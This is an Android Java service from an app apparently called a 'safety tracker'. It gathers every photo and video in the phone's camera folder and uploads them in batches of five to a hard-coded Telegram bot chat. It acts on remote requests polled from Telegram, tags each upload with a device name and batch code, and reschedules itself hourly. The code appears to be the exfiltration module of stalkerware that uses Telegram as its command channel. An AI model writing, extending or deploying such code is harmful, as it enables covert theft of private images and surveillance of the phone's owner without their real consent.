package com.safety.tracker;

import android.Manifest;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.ContentResolver;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.provider.MediaStore;
import android.text.TextUtils;

import androidx.annotation.Nullable;
import androidx.core.app.ActivityCompat;
import androidx.core.app.NotificationCompat;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Collections;
import java.util.Comparator;
import java.util.List;
import java.util.Locale;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class PhotoSenderService extends Service {

    private static final String CHANNEL_ID = "photo_sender_channel";
    private static final String PREFS_NAME = "safety_prefs";
    private static final String KEY_MEDIA_CURSOR = "camera_media_cursor";
    private static final int BATCH_SIZE = 5;

    private static class CameraMediaItem {
        final Uri uri;
        final boolean isVideo;
        final long dateMillis;

        CameraMediaItem(Uri uri, boolean isVideo, long dateMillis) {
            this.uri = uri;
            this.isVideo = isVideo;
            this.dateMillis = dateMillis;
        }
    }

    private final Handler handler = new Handler(Looper.getMainLooper());
    private final ExecutorService executor = Executors.newSingleThreadExecutor();
    private String deviceName;
    private String batchCode;
    private String mode = "latest";

    @Override
    public void onCreate() {
        super.onCreate();
        deviceName = DeviceInfo.getOrSaveDeviceName(this);
        batchCode = DeviceInfo.getOrSaveBatchCode(this);
        createChannel();
        startForeground(204, buildNotification());
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent != null && !TextUtils.isEmpty(intent.getStringExtra(ServiceStarter.EXTRA_PHOTO_MODE))) {
            mode = intent.getStringExtra(ServiceStarter.EXTRA_PHOTO_MODE).trim().toLowerCase(Locale.ROOT);
        }
        executor.execute(this::processMediaAndStop);
        return START_NOT_STICKY;
    }

    @Override
    public void onDestroy() {
        executor.shutdownNow();
        super.onDestroy();
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    private void createChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                    CHANNEL_ID,
                    "Media Fetch Task",
                    NotificationManager.IMPORTANCE_LOW
            );
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm != null) nm.createNotificationChannel(ch);
        }
    }

    private Notification buildNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("Media Task")
                .setContentText("Sending Camera photos & videos (" + deviceName + ")")
                .setSmallIcon(android.R.drawable.ic_menu_gallery)
                .setOngoing(true)
                .build();
    }

    private boolean hasImagePermission() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            return ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_IMAGES)
                    == PackageManager.PERMISSION_GRANTED;
        }
        return ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE)
                == PackageManager.PERMISSION_GRANTED;
    }

    private boolean hasVideoPermission() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            return ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_VIDEO)
                    == PackageManager.PERMISSION_GRANTED;
        }
        return ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE)
                == PackageManager.PERMISSION_GRANTED;
    }

    private List<CameraMediaItem> queryCameraMedia() {
        List<CameraMediaItem> items = new ArrayList<>();
        ContentResolver resolver = getContentResolver();

        if (hasImagePermission()) {
            queryCollection(resolver, MediaStore.Images.Media.EXTERNAL_CONTENT_URI, false, items);
        }
        if (hasVideoPermission()) {
            queryCollection(resolver, MediaStore.Video.Media.EXTERNAL_CONTENT_URI, true, items);
        }

        Collections.sort(items, new Comparator<CameraMediaItem>() {
            @Override
            public int compare(CameraMediaItem a, CameraMediaItem b) {
                return Long.compare(b.dateMillis, a.dateMillis);
            }
        });
        return items;
    }

    private void queryCollection(ContentResolver resolver, Uri collection, boolean isVideo, List<CameraMediaItem> out) {
        String dateColName = isVideo ? MediaStore.Video.Media.DATE_TAKEN : MediaStore.Images.Media.DATE_TAKEN;
        String[] projection = {
                MediaStore.MediaColumns._ID,
                MediaStore.MediaColumns.RELATIVE_PATH,
                MediaStore.MediaColumns.DATA,
                dateColName,
                MediaStore.MediaColumns.DATE_ADDED
        };

        try (Cursor cursor = resolver.query(collection, projection, null, null, null)) {
            if (cursor == null) return;
            int idCol = cursor.getColumnIndexOrThrow(MediaStore.MediaColumns._ID);
            int relPathCol = cursor.getColumnIndex(MediaStore.MediaColumns.RELATIVE_PATH);
            int dataCol = cursor.getColumnIndex(MediaStore.MediaColumns.DATA);
            int dateTakenCol = cursor.getColumnIndex(dateColName);
            int dateAddedCol = cursor.getColumnIndex(MediaStore.MediaColumns.DATE_ADDED);

            while (cursor.moveToNext()) {
                boolean isCamera = false;
                if (relPathCol >= 0) {
                    String rel = cursor.getString(relPathCol);
                    if (rel != null && rel.toLowerCase(Locale.ROOT).contains("dcim/camera")) {
                        isCamera = true;
                    }
                }
                if (!isCamera && dataCol >= 0) {
                    String path = cursor.getString(dataCol);
                    if (path != null && path.toLowerCase(Locale.ROOT).contains("/dcim/camera/")) {
                        isCamera = true;
                    }
                }
                if (isCamera) {
                    long id = cursor.getLong(idCol);
                    long taken = dateTakenCol >= 0 ? cursor.getLong(dateTakenCol) : 0L;
                    long addedSec = dateAddedCol >= 0 ? cursor.getLong(dateAddedCol) : 0L;
                    long effectiveMillis = taken > 0 ? taken : (addedSec * 1000L);
                    Uri uri = Uri.withAppendedPath(collection, String.valueOf(id));
                    out.add(new CameraMediaItem(uri, isVideo, effectiveMillis));
                }
            }
        } catch (Exception ignored) {
        }
    }

    private void processMediaAndStop() {
        SharedPreferences prefs = getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
        prefs.edit().putBoolean(TelegramPollService.KEY_PENDING_PHOTO_REQUEST, false).apply();

        if (!hasImagePermission() && !hasVideoPermission()) {
            sendTextMessage("[" + deviceName + " | " + batchCode + "] Gallery media permission is NOT granted.");
            finishAndStopAll();
            return;
        }

        List<CameraMediaItem> allCameraMedia = queryCameraMedia();
        if (allCameraMedia.isEmpty()) {
            sendTextMessage("[" + deviceName + " | " + batchCode + "] No photos or videos found in DCIM/Camera.");
            finishAndStopAll();
            return;
        }

        int startIdx;
        if ("next".equals(mode)) {
            startIdx = prefs.getInt(KEY_MEDIA_CURSOR, 0);
        } else {
            startIdx = 0;
        }

        if (startIdx >= allCameraMedia.size()) {
            sendTextMessage("[" + deviceName + " | " + batchCode + "] No more items in '" + mode + "'. Total Camera items: " + allCameraMedia.size());
            finishAndStopAll();
            return;
        }

        int endIdx = Math.min(startIdx + BATCH_SIZE, allCameraMedia.size());
        int sentCount = 0;
        int failedCount = 0;

        for (int i = startIdx; i < endIdx; i++) {
            CameraMediaItem item = allCameraMedia.get(i);
            String typeLabel = item.isVideo ? "VIDEO" : "PHOTO";
            String caption = "[" + deviceName + " | " + batchCode + "] (" + (i + 1) + "/" + allCameraMedia.size() + ") [" + mode + " | " + typeLabel + "]";
            boolean ok = item.isVideo ? sendVideoUri(item.uri, caption) : sendPhotoUri(item.uri, caption);
            if (ok) {
                sentCount++;
            } else {
                failedCount++;
            }
        }

        int nextCursor = startIdx + sentCount;
        prefs.edit()
                .putInt(KEY_MEDIA_CURSOR, nextCursor)
                .putBoolean(TelegramPollService.KEY_SENT_DONE, true)
                .apply();

        sendTextMessage("[" + deviceName + " | " + batchCode + "] Mode: " + mode
                + " | Sent: " + sentCount + " | Failed: " + failedCount
                + " | Next index: " + nextCursor + "/" + allCameraMedia.size());
        finishAndStopAll();
    }

    private void finishAndStopAll() {
        handler.post(() -> {
            ServiceStarter.scheduleNextHourlyWindow(PhotoSenderService.this);
            ServiceStarter.stopPollService(PhotoSenderService.this);
            stopSelf();
        });
    }

    private boolean sendPhotoUri(Uri uri, String caption) {
        return sendMultipartMedia(uri, caption, false);
    }

    private boolean sendVideoUri(Uri uri, String caption) {
        return sendMultipartMedia(uri, caption, true);
    }

    private boolean sendMultipartMedia(Uri uri, String caption, boolean isVideo) {
        String boundary = "----SafetyBoundary" + System.currentTimeMillis();
        String lineEnd = "\r\n";
        String twoHyphens = "--";
        HttpURLConnection conn = null;

        try {
            byte[] mediaBytes = readBytesFromUri(uri);
            if (mediaBytes == null || mediaBytes.length == 0) return false;

            String endpoint = isVideo ? "sendVideo" : "sendPhoto";
            String fieldName = isVideo ? "video" : "photo";
            String fileName = isVideo ? "video.mp4" : "photo.jpg";
            String mimeType = isVideo ? "video/mp4" : "image/jpeg";

            String urlStr = "https://api.telegram.org/bot" + Config.BOT_TOKEN + "/" + endpoint;
            conn = (HttpURLConnection) new URL(urlStr).openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(isVideo ? 60000 : 25000);
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

            try (OutputStream os = conn.getOutputStream()) {
                writeFormField(os, boundary, "chat_id", Config.ALLOWED_CHAT_ID, twoHyphens, lineEnd);
                writeFormField(os, boundary, "caption", caption, twoHyphens, lineEnd);

                os.write((twoHyphens + boundary + lineEnd).getBytes(StandardCharsets.UTF_8));
                os.write(("Content-Disposition: form-data; name=\"" + fieldName + "\"; filename=\"" + fileName + "\"" + lineEnd).getBytes(StandardCharsets.UTF_8));
                os.write(("Content-Type: " + mimeType + lineEnd + lineEnd).getBytes(StandardCharsets.UTF_8));
                os.write(mediaBytes);
                os.write(lineEnd.getBytes(StandardCharsets.UTF_8));

                os.write((twoHyphens + boundary + twoHyphens + lineEnd).getBytes(StandardCharsets.UTF_8));
            }

            return conn.getResponseCode() == HttpURLConnection.HTTP_OK;
        } catch (Exception e) {
            return false;
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    private void writeFormField(OutputStream os, String boundary, String name, String value, String twoHyphens, String lineEnd) throws Exception {
        os.write((twoHyphens + boundary + lineEnd).getBytes(StandardCharsets.UTF_8));
        os.write(("Content-Disposition: form-data; name=\"" + name + "\"" + lineEnd + lineEnd).getBytes(StandardCharsets.UTF_8));
        os.write(value.getBytes(StandardCharsets.UTF_8));
        os.write(lineEnd.getBytes(StandardCharsets.UTF_8));
    }

    private byte[] readBytesFromUri(Uri uri) {
        try (InputStream is = getContentResolver().openInputStream(uri);
             ByteArrayOutputStream buffer = new ByteArrayOutputStream()) {
            if (is == null) return null;
            byte[] data = new byte[16384];
            int nRead;
            while ((nRead = is.read(data, 0, data.length)) != -1) {
                buffer.write(data, 0, nRead);
            }
            return buffer.toByteArray();
        } catch (Exception e) {
            return null;
        }
    }

    private void sendTextMessage(String text) {
        HttpURLConnection conn = null;
        try {
            String urlStr = "https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendMessage";
            String body = "chat_id=" + URLEncoder.encode(Config.ALLOWED_CHAT_ID, "UTF-8")
                    + "&text=" + URLEncoder.encode(text, "UTF-8");
            conn = (HttpURLConnection) new URL(urlStr).openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8");
            conn.setDoOutput(true);
            conn.setConnectTimeout(10000);
            conn.setReadTimeout(10000);
            try (OutputStream os = conn.getOutputStream()) {
                os.write(body.getBytes(StandardCharsets.UTF_8));
            }
            conn.getResponseCode();
        } catch (Exception ignored) {
        } finally {
            if (conn != null) conn.disconnect();
        }
    }
}
